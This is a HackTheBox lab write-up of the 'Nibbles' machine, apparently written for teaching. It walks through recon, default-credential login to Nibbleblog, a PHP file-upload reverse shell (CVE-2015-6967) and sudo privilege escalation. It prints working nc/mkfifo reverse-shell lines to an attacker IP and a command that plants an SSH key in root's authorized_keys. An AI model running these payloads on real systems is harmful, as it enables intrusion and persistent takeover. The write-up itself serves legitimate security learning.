# HackTheBox — Nibbles

| Information | Details |
|-------------|---------|
| **OS** | Linux |
| **Difficulty** | Easy |
| **IP** | 10.10.10.75 |
| **Release** | 14 Feb 2018 |
| **Key Skills** | CMS exploitation, File upload bypass, Sudo misconfiguration |

---

## Reconnaissance

### Nmap Scan

```bash
nmap -sC -sV -oA scans/initial 10.10.10.75
```

```
Nmap scan report for 10.10.10.75
Host is up (0.046s latency)
Not shown: 998 closed ports
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 c4:f8:ad:e8:f8:04:77:de:cf:15:0d:63:0a:18:7e:49 (RSA)
|_  256 22:8f:b1:97:bf:0f:17:08:fc:7e:2c:8f:e9:1c:1d:c6 (ECDSA)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
```

**Analysis:** Two ports open — SSH (22) and HTTP (80). SSH is unlikely to be the initial entry point without credentials, so we focus on the web application. Apache 2.4.18 on Ubuntu.

---

## Enumeration

### Web Application

Visiting `http://10.10.10.75` shows a simple page with the text:

```
Hello world!
```

**Checking the page source is critical** — even "simple" pages can reveal information:

```html
<!-- /nibbleblog/ directory... nothing interesting here! -->
```

**Why checking source matters:** Developers often leave comments in HTML. This comment reveals a hidden directory: `/nibbleblog/`. This is a classic information leakage that could have been missed if we only looked at the rendered page.

### Exploring Nibbleblog

```
http://10.10.10.75/nibbleblog/
```

This reveals a Nibbleblog installation — a lightweight blog CMS written in PHP.

### CMS Enumeration

```bash
# Identify Nibbleblog version
curl http://10.10.10.75/nibbleblog/README
# Or check: http://10.10.10.75/nibbleblog/content/private/config.xml
```

From the config file or README, we identify:
- **CMS:** Nibbleblog
- **Version:** 4.0.3

```bash
# Search for known vulnerabilities
searchsploit nibbleblog
```

```
Nibbleblog 4.0.3 - Multiple Vulnerabilities    | php/webapps/38489.txt
Nibbleblog 4.0.3 - Arbitrary File Upload (Metasploit) | php/remote/38489.rb
```

### Admin Panel Discovery

```
http://10.10.10.75/nibbleblog/admin.php
```

The admin login page is accessible. We need credentials.

### Credential Brute Force

Common default credentials for Nibbleblog:
- `admin:admin` — No
- `admin:nibbles` — No
- `admin:password` — No

But wait — the machine name is "Nibbles." In CTF contexts, the machine name itself is often a hint for credentials.

```
Username: admin
Password: nibbles
```

**Success!** The credentials `admin:nibbles` work.

**Why this works:** Default or weak credentials are one of the most common vulnerabilities in real-world engagements. The machine name hinting at the password is specific to CTFs, but the principle of trying default credentials and machine-name-based passwords applies universally.

---

## Exploitation

### File Upload Vulnerability (CVE-2015-6967)

Nibbleblog 4.0.3 allows authenticated administrators to upload files via the "My Image" plugin. The vulnerability is that the plugin does not properly validate file types, allowing PHP file upload.

**Step 1: Create a PHP reverse shell**

```php
<?php system('rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.10.14.X 4444 > /tmp/f'); ?>
```

Save as `shell.php`.

**Step 2: Upload via the My Image plugin**

1. Navigate to: `http://10.10.10.75/nibbleblog/admin.php?controller=plugin&action=config&plugin=my_image`
2. Upload `shell.php` via the image upload form
3. The server may show a warning about the file type but the file is still saved

**Step 3: Access the uploaded shell**

The uploaded file is saved at:
```
http://10.10.10.75/nibbleblog/content/private/plugins/my_image/image.php
```

**Step 4: Catch the reverse shell**

```bash
# On attacker machine:
nc -lvnp 4444

# Trigger the shell by visiting the uploaded file
curl http://10.10.10.75/nibbleblog/content/private/plugins/my_image/image.php
```

```bash
# Upgrade the shell
python -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm

nibbler@Nibbles:/var/www/html/nibbleblog/content/private/plugins/my_image$ whoami
nibbler
```

**Why this vulnerability exists:** The "My Image" plugin performs only client-side validation of file types (or insufficient server-side validation). An administrator can upload a PHP file that the server then executes when accessed. The issue is that Nibbleblog trusts authenticated administrators to only upload images, but an attacker with admin access can abuse this trust.

---

## Privilege Escalation

### Enumeration

```bash
nibbler@Nibbles:~$ sudo -l
Matching Defaults entries for nibbler on Nibbles:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User nibbler may run the following commands on Nibbles:
    (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh
```

**Critical finding:** `nibbler` can run `/home/nibbler/personal/stuff/monitor.sh` as root without a password.

### Checking the Script

```bash
nibbler@Nibbles:~$ ls -la /home/nibbler/personal/stuff/monitor.sh
ls: cannot access '/home/nibbler/personal/stuff/monitor.sh': No such file or directory

nibbler@Nibbles:~$ ls -la /home/nibbler/personal/
ls: cannot access '/home/nibbler/personal/': No such file or directory
```

**The directory and script don't exist yet!** But since we have write access to our home directory (`/home/nibbler/`), we can create the directory structure and the script ourselves.

**Why this works:** The sudo configuration allows running the script at that path as root. It doesn't check if the script existed when sudoers was configured — it just checks the path at runtime. If we can write to that path, we control what root executes.

### Exploitation

```bash
# Create the directory structure
nibbler@Nibbles:~$ mkdir -p /home/nibbler/personal/stuff

# Create the malicious script
nibbler@Nibbles:~$ echo '/bin/bash' > /home/nibbler/personal/stuff/monitor.sh
nibbler@Nibbles:~$ chmod +x /home/nibbler/personal/stuff/monitor.sh

# Execute as root
nibbler@Nibbles:~$ sudo /home/nibbler/personal/stuff/monitor.sh
root@Nibbles:~# whoami
root
root@Nibbles:~# id
uid=0(root) gid=0(root) groups=0(root)
```

**Alternative — one-liner approach:**
```bash
nibbler@Nibbles:~$ echo 'rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.10.14.X 5555 > /tmp/f' > /home/nibbler/personal/stuff/monitor.sh
nibbler@Nibbles:~$ chmod +x /home/nibbler/personal/stuff/monitor.sh
nibbler@Nibbles:~$ sudo /home/nibbler/personal/stuff/monitor.sh
```

**Alternative — add SSH key for persistence:**
```bash
echo 'mkdir -p /root/.ssh && echo "<your_pub_key>" >> /root/.ssh/authorized_keys' > /home/nibbler/personal/stuff/monitor.sh
sudo /home/nibbler/personal/stuff/monitor.sh
```

---

## Flags

```
user.txt: <located in /home/nibbler/user.txt>
root.txt: <located in /root/root.txt>
```

---

## Key Takeaways

1. **Always check HTML source code** — The comment `<!-- /nibbleblog/ directory... -->` was the entry point for the entire chain. If we had only looked at the rendered page, we would have missed this entirely. View source on every page.

2. **Machine names are hints** — In CTFs, the machine name often hints at credentials or vulnerabilities. "Nibbles" → "nibbles" password. In real engagements, try company names, product names, and project names as passwords.

3. **CMS vulnerabilities are well-documented** — Nibbleblog 4.0.3 has known, publicly documented vulnerabilities. Always identify the CMS and version, then search Exploit-DB and GitHub for known issues.

4. **File upload in admin panels** — Even authenticated file upload can be dangerous. The principle of "admin is trusted" breaks down when admin credentials are weak or default. Defense in depth means validating file uploads even for administrators.

5. **Sudo with writable scripts** — This is one of the most common and straightforward privesc vectors. If sudo allows you to run a script as root, and you can write to that script path, you own the system. The key insight here was that the script didn't even need to exist — we could create it.

6. **Missing scripts in sudoers** — When a sudoers entry references a script that doesn't exist, it's a misconfiguration. The administrator likely intended for the script to be pre-installed but forgot, or removed it without updating sudoers. This creates an opportunity for any user who can write to that path.

7. **The chain matters** — This machine required chaining multiple low-severity issues: an HTML comment leaking a path, default credentials, a known file upload vulnerability, and a sudo misconfiguration. Individually, none of these are critical. Together, they lead to complete system compromise. This is why thorough enumeration is essential.
